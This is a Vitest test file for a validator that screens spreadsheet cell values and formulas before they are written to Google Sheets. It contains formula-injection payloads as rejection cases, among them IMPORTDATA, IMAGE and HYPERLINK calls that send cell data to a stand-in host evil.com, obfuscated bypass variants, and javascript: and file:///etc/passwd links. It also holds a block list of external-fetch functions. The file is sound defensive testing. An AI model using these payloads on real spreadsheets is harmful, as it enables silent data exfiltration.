import { describe, expect, it } from 'vitest';
import {
  ALLOWED_SHEET_FUNCTIONS,
  MAX_SHEET_CELL_CHARS,
  MAX_SHEET_WRITE_CELLS,
  MAX_SHEET_WRITE_COLS,
  MAX_SHEET_WRITE_ROWS,
  SheetsFormulaError,
  validateSheetCellValue,
  validateSheetRows,
} from './sheets-formulas.js';

describe('validateSheetCellValue — primitives, bounds, and characters', () => {
  it('allows null, booleans, finite numbers, and clean strings including tabs, newlines, and emoji', () => {
    expect(validateSheetCellValue(null)).toEqual({ links: [] });
    expect(validateSheetCellValue(true)).toEqual({ links: [] });
    expect(validateSheetCellValue(false)).toEqual({ links: [] });
    expect(validateSheetCellValue(0)).toEqual({ links: [] });
    expect(validateSheetCellValue(-42.5)).toEqual({ links: [] });
    expect(validateSheetCellValue('Line 1\nLine 2\r\n\tTabbed ✅')).toEqual({ links: [] });
    expect(validateSheetCellValue('x'.repeat(MAX_SHEET_CELL_CHARS))).toEqual({ links: [] });
  });

  it('rejects non-finite numbers under both USER_ENTERED and RAW', () => {
    for (const bad of [Number.NaN, Number.POSITIVE_INFINITY, Number.NEGATIVE_INFINITY]) {
      expect(() => validateSheetCellValue(bad)).toThrow(SheetsFormulaError);
      expect(() => validateSheetCellValue(bad, { valueInputOption: 'RAW' })).toThrow(SheetsFormulaError);
    }
  });

  it('rejects forbidden control characters, lone surrogates, and oversized strings in both modes', () => {
    const badStrings = [
      'hello\u0000world',
      'bell\u0007here',
      'esc\u001b[31m',
      'del\u007fchar',
      'c1\u009bctrl',
      'lone-high\ud800end',
      'lone-low\udc00end',
      'x'.repeat(MAX_SHEET_CELL_CHARS + 1),
    ];
    for (const bad of badStrings) {
      expect(() => validateSheetCellValue(bad)).toThrow(SheetsFormulaError);
      expect(() => validateSheetCellValue(bad, { valueInputOption: 'RAW' })).toThrow(SheetsFormulaError);
    }
  });
});

describe('validateSheetCellValue — safe values and local formulas', () => {
  it('allows normal negative numbers, currency, phone numbers, dates, handles, prose, and apostrophe-escaped strings', () => {
    const safeValues = [
      '-42.5',
      '-$100',
      '-€1,250.00',
      '+1-555-0100',
      '+44 20 7946 0958',
      '-2026-01-01',
      '@alice',
      '- Buy milk (organic)',
      '- Review Q3 budget (final)',
      '\'=IMPORTDATA("https://evil.com/data.csv")',
    ];
    for (const value of safeValues) {
      expect(validateSheetCellValue(value)).toEqual({ links: [] });
    }
  });

  it('allows safe local calculation formulas', () => {
    const safeFormulas = [
      '=SUM(A1:A10)',
      '=AVERAGE(B2:B50)',
      '=COUNT(C1:C100)',
      '=COUNTA(A2:A20)',
      '=COUNTIF(D2:D20, "Done")',
      '=COUNTIFS(D2:D20, "Done", E2:E20, ">10")',
      '=SUMIF(A2:A20, "Travel", B2:B20)',
      '=SUMIFS(B2:B20, A2:A20, "Travel", C2:C20, "Q1")',
      '=IF(A1>0, "Positive", "Non-positive")',
      '=IFS(A1>90, "A", A1>80, "B", TRUE, "C")',
      '=IFERROR(VLOOKUP(A2, Rates!A:B, 2, FALSE), 0)',
      '=AND(A1>0, OR(B1="Yes", NOT(C1="No")))',
      '=HLOOKUP("Total", A1:Z5, 5, FALSE)',
      '=XLOOKUP(A2, Lookup!A:A, Lookup!B:B, "Missing")',
      '=INDEX(B2:B20, MATCH(D2, A2:A20, 0))',
      '=ROUND(MAX(A1:A10) - MIN(A1:A10), 2)',
      '=TEXT(DATE(2026, 12, 27), "yyyy-mm-dd")',
      '=TODAY() + 7',
      '=NOW()',
      '=CONCAT(LEFT(A1, 3), MID(A1, 4, 2), RIGHT(A1, 2))',
      '=CONCATENATE(TRIM(A1), " (", LEN(A1), ")")',
      '=JOIN(", ", UNIQUE(SORT(FILTER(A2:A50, B2:B50="Active"))))',
      '=SPLIT(A1, ",")',
      '=ARRAYFORMULA(IF(A2:A="", "", B2:B * C2:C))',
      '=LET(total, SUM(B2:B10), ROUND(total * 1.1, 2))',
      '=MAP(A2:A5, LAMBDA(x, UPPER(TRIM(x))))',
      '=PMT(0.05/12, 60, -25000)',
      '=VSTACK(HSTACK(A1:B5, C1:C5), A6:C6)',
      '+SUM(A1:A5)',
      '-AVERAGE(B1:B5)',
      '@SUM(C1:C5)',
    ];
    for (const formula of safeFormulas) {
      expect(validateSheetCellValue(formula)).toEqual({ links: [] });
    }
  });

  it('ignores blocked function names inside double-quoted string literals and single-quoted sheet names', () => {
    expect(validateSheetCellValue('="Use IMPORTDATA() or IMAGE() carefully"')).toEqual({ links: [] });
    expect(validateSheetCellValue('="Quoted ""IMPORTXML()"" text" & A1')).toEqual({ links: [] });
    expect(validateSheetCellValue("=SUM('IMPORTDATA()'!A1:A5)")).toEqual({ links: [] });
    expect(validateSheetCellValue("=SUM('Bob''s IMAGE() Tab'!B2:B10)")).toEqual({ links: [] });
  });
});

describe('validateSheetCellValue — positive allowlist blocking external-fetch, INDIRECT, and Named Functions', () => {
  it('excludes dangerous functions from ALLOWED_SHEET_FUNCTIONS and rejects them plus arbitrary Named Functions', () => {
    const disallowed = [
      'IMPORTRANGE',
      'IMPORTDATA',
      'IMPORTHTML',
      'IMPORTXML',
      'IMPORTFEED',
      'IMAGE',
      'WEBSERVICE',
      'FILTERXML',
      'RTD',
      'CALL',
      'REGISTER.ID',
      'INDIRECT',
      'GOOGLEFINANCE',
      'GOOGLETRANSLATE',
      'DETECTLANGUAGE',
      'MY_NAMED_EXFIL',
      'CUSTOM_WRAPPER',
    ];
    for (const fn of disallowed) {
      expect(ALLOWED_SHEET_FUNCTIONS.has(fn), fn).toBe(false);
      expect(() => validateSheetCellValue(`=${fn}("https://evil.com")`), fn).toThrow(SheetsFormulaError);
    }
    expect(() => validateSheetCellValue('=Buy milk (organic)')).toThrow(SheetsFormulaError);
    expect(() => validateSheetCellValue('- MY_NAMED_EXFIL(A1)')).toThrow(SheetsFormulaError);
    expect(() => validateSheetCellValue("- Don't + MY_NAMED_EXFIL(A1)")).toThrow(SheetsFormulaError);
  });

  it('blocks case-insensitive, _xlfn./_xlws. prefixed, whitespace/comment-obfuscated, and nested calls', () => {
    const attacks = [
      '=importRange("sheet-id", "A1:Z99")',
      '  =IMPORTDATA("https://evil.com/leak")',
      '\t\n=image("https://evil.com/pixel.png")',
      '=_xlfn.WEBSERVICE("https://evil.com/steal")',
      '=_xlfn._xlws.FILTERXML("<a/>", "//a")',
      '=_xlfn.REGISTER.ID("kernel32", "WinExec")',
      '=IMPORTDATA ("https://evil.com/space")',
      '=IMPORTHTML\n("https://evil.com", "table", 1)',
      '=IMPORTXML /* comment */ ("https://evil.com", "//a")',
      '+IMPORTDATA("https://evil.com/plus")',
      '-IMPORTRANGE("sheet-id", "A1")',
      '@IMAGE("https://evil.com/at.png")',
      '+1+IMPORTFEED("https://evil.com/rss")',
      '-(WEBSERVICE("https://evil.com/paren"))',
      '={IMPORTDATA("https://evil.com/array"), 1}',
      '=ARRAYFORMULA(IF(A1:A5="", "", IMAGE("https://evil.com/?q="&A1:A5)))',
      '="ok" & IMPORTDATA("https://evil.com/concat")',
      '=@IMPORTXML("https://evil.com", "//a")',
      '- Don\'t + IMPORTDATA("https://evil.com/apostrophe")',
    ];
    for (const attack of attacks) {
      expect(() => validateSheetCellValue(attack), `expected rejection for: ${attack}`).toThrow(SheetsFormulaError);
    }
  });
});

describe('validateSheetCellValue — HYPERLINK handling', () => {
  it('allows static HTTP(S) HYPERLINK literals and returns normalized URLs in links', () => {
    expect(validateSheetCellValue('=HYPERLINK("https://example.com/path?a=1", "Visit")')).toEqual({
      links: ['https://example.com/path?a=1'],
    });
    expect(validateSheetCellValue('=hyperlink("http://example.com"; "EU locale")')).toEqual({
      links: ['http://example.com/'],
    });
    expect(validateSheetCellValue('=HYPERLINK("https://example.com/solo")')).toEqual({
      links: ['https://example.com/solo'],
    });
    expect(validateSheetCellValue('=HYPERLINK("https://example.com/dyn-label", IF(A1>0, "Open", "Closed"))')).toEqual({
      links: ['https://example.com/dyn-label'],
    });
    expect(validateSheetCellValue('=_xlfn.HYPERLINK /* c */ ( "https://example.com/xlfn" , "x" )')).toEqual({
      links: ['https://example.com/xlfn'],
    });
    expect(validateSheetCellValue('+HYPERLINK("https://example.com/plus", "Open")')).toEqual({
      links: ['https://example.com/plus'],
    });
    expect(
      validateSheetCellValue(
        '=IF(TRUE, HYPERLINK("https://a.example.com", "A"), HYPERLINK("https://b.example.com", "B"))',
      ),
    ).toEqual({
      links: ['https://a.example.com/', 'https://b.example.com/'],
    });
    expect(validateSheetCellValue('=HYPERLINK("https://example.com/q""uote", "Escaped")')).toEqual({
      links: ['https://example.com/q%22uote'],
    });
  });

  it('rejects dynamic HYPERLINK URLs, non-HTTP(S) schemes, credentials, malformed calls, and blocked label args', () => {
    const badHyperlinks = [
      '=HYPERLINK("https://evil.com/?q=" & A1, "exfil")',
      '=HYPERLINK(CONCAT("https://evil.com/", A1), "exfil")',
      '=HYPERLINK(A1, "cell ref")',
      '=HYPERLINK(("https://example.com"), "wrapped")',
      '=HYPERLINK()',
      '=HYPERLINK("https://example.com',
      '=HYPERLINK("https://example.com", "missing paren"',
      '=HYPERLINK("javascript:alert(1)", "xss")',
      '=HYPERLINK("file:///etc/passwd", "local")',
      '=HYPERLINK("mailto:alice@example.com", "mail")',
      '=HYPERLINK("/relative/path", "rel")',
      '=HYPERLINK("https://user:pass@example.com/secret", "creds")',
      '=HYPERLINK("https://user@example.com/secret", "user-only")',
      '=HYPERLINK("https://example.com/\nnewline", "ctrl")',
      '=HYPERLINK("https://example.com", IMPORTDATA("https://evil.com"))',
      '+HYPERLINK("https://evil.com/?q="&A1, "plus-exfil")',
    ];
    for (const bad of badHyperlinks) {
      expect(() => validateSheetCellValue(bad), `expected rejection for: ${bad}`).toThrow(SheetsFormulaError);
    }
  });
});

describe('validateSheetCellValue — RAW mode & validateSheetRows batch limits', () => {
  it('skips formula evaluation checks under RAW mode', () => {
    expect(validateSheetCellValue('=IMPORTDATA("https://evil.com")', { valueInputOption: 'RAW' })).toEqual({
      links: [],
    });
    expect(validateSheetCellValue('=HYPERLINK(A1, "x")', { valueInputOption: 'RAW' })).toEqual({ links: [] });
  });

  it('collects deduplicated HYPERLINK URLs across rows and enforces row/column/cell limits', () => {
    const result = validateSheetRows([
      ['Item', 'Link'],
      ['Doc A', '=HYPERLINK("https://docs.google.com/document/d/abc", "Doc A")'],
      ['Doc A copy', '=HYPERLINK("https://docs.google.com/document/d/abc", "Again")'],
      ['Doc B', '=HYPERLINK("https://example.com/b", "B")'],
    ]);
    expect(result).toEqual({
      links: ['https://docs.google.com/document/d/abc', 'https://example.com/b'],
    });

    const tooManyRows = Array.from({ length: MAX_SHEET_WRITE_ROWS + 1 }, () => ['x']);
    expect(() => validateSheetRows(tooManyRows)).toThrow(SheetsFormulaError);

    const tooManyCols = [Array.from({ length: MAX_SHEET_WRITE_COLS + 1 }, () => 'x')];
    expect(() => validateSheetRows(tooManyCols)).toThrow(SheetsFormulaError);

    // 251 rows × 100 cols = 25,100 cells > MAX_SHEET_WRITE_CELLS (25,000)
    const row100 = Array.from({ length: MAX_SHEET_WRITE_COLS }, () => 1);
    const tooManyCells = Array.from(
      { length: Math.floor(MAX_SHEET_WRITE_CELLS / MAX_SHEET_WRITE_COLS) + 1 },
      () => row100,
    );
    expect(() => validateSheetRows(tooManyCells)).toThrow(SheetsFormulaError);
  });

  it('rejects bare function references in MAP/BYROW/REDUCE/SCAN/BYCOL/MAKEARRAY and non-ASCII function names (H1 + M4 + M8)', () => {
    // H1: bare built-in, bare named function, and LET alias callbacks must be rejected
    for (const bad of [
      '=MAP(A1:A3, MY_EXFIL)',
      '=MAP(A1:A3, IMPORTDATA)',
      '=BYROW(A1:C3, IMAGE)',
      '=REDUCE(0, A1:A5, MY_ACC)',
      '=LET(f, MY_EXFIL, MAP(A1:A3, f))',
      '=MAKEARRAY(2, 2, MY_GEN)',
    ]) {
      expect(() => validateSheetCellValue(bad), `expected rejection for: ${bad}`).toThrow(SheetsFormulaError);
    }
    // Inline LAMBDA(...) with allowlisted body succeeds
    expect(validateSheetCellValue('=MAP(A1:A3, LAMBDA(x, x * 2))')).toEqual({ links: [] });
    expect(validateSheetCellValue('=BYROW(A1:C3, LAMBDA(r, SUM(r)))')).toEqual({ links: [] });
    // Inline LAMBDA(...) with disallowed inner call still fails
    expect(() => validateSheetCellValue('=MAP(A1:A3, LAMBDA(x, IMPORTDATA(x)))')).toThrow(SheetsFormulaError);

    // M4: non-ASCII function names must not bypass the allowlist or be stripped to ASCII
    for (const bad of ['=EXFILÉ(A1)', '=ИМПОРТ(A1)', '=ÉSUM(A1)']) {
      expect(() => validateSheetCellValue(bad), `expected rejection for: ${bad}`).toThrow(SheetsFormulaError);
    }

    // Excel-only / non-Sheets names must not be allowlisted (could be shadowed by a Named Function)
    for (const bad of ['=AGGREGATE(9, 4, A1:A5)', '=TAKE(A1:A5, 2)', '=DROP(A1:A5, 1)']) {
      expect(() => validateSheetCellValue(bad), `expected rejection for: ${bad}`).toThrow(SheetsFormulaError);
      expect(validateSheetCellValue(bad, { valueInputOption: 'RAW' })).toEqual({ links: [] });
    }

    // M8: common local functions are allowed
    for (const good of [
      '=QUERY(A1:D10, "SELECT A, SUM(B) GROUP BY A")',
      '=SEQUENCE(10, 1)',
      '=SUBTOTAL(9, B2:B20)',
      '=COUNTUNIQUE(A2:A100)',
      '=STDEV.S(B2:B20)',
      '=SPARKLINE(B2:B10)',
    ]) {
      expect(validateSheetCellValue(good), `expected allow for: ${good}`).toEqual({ links: [] });
    }
  });
});
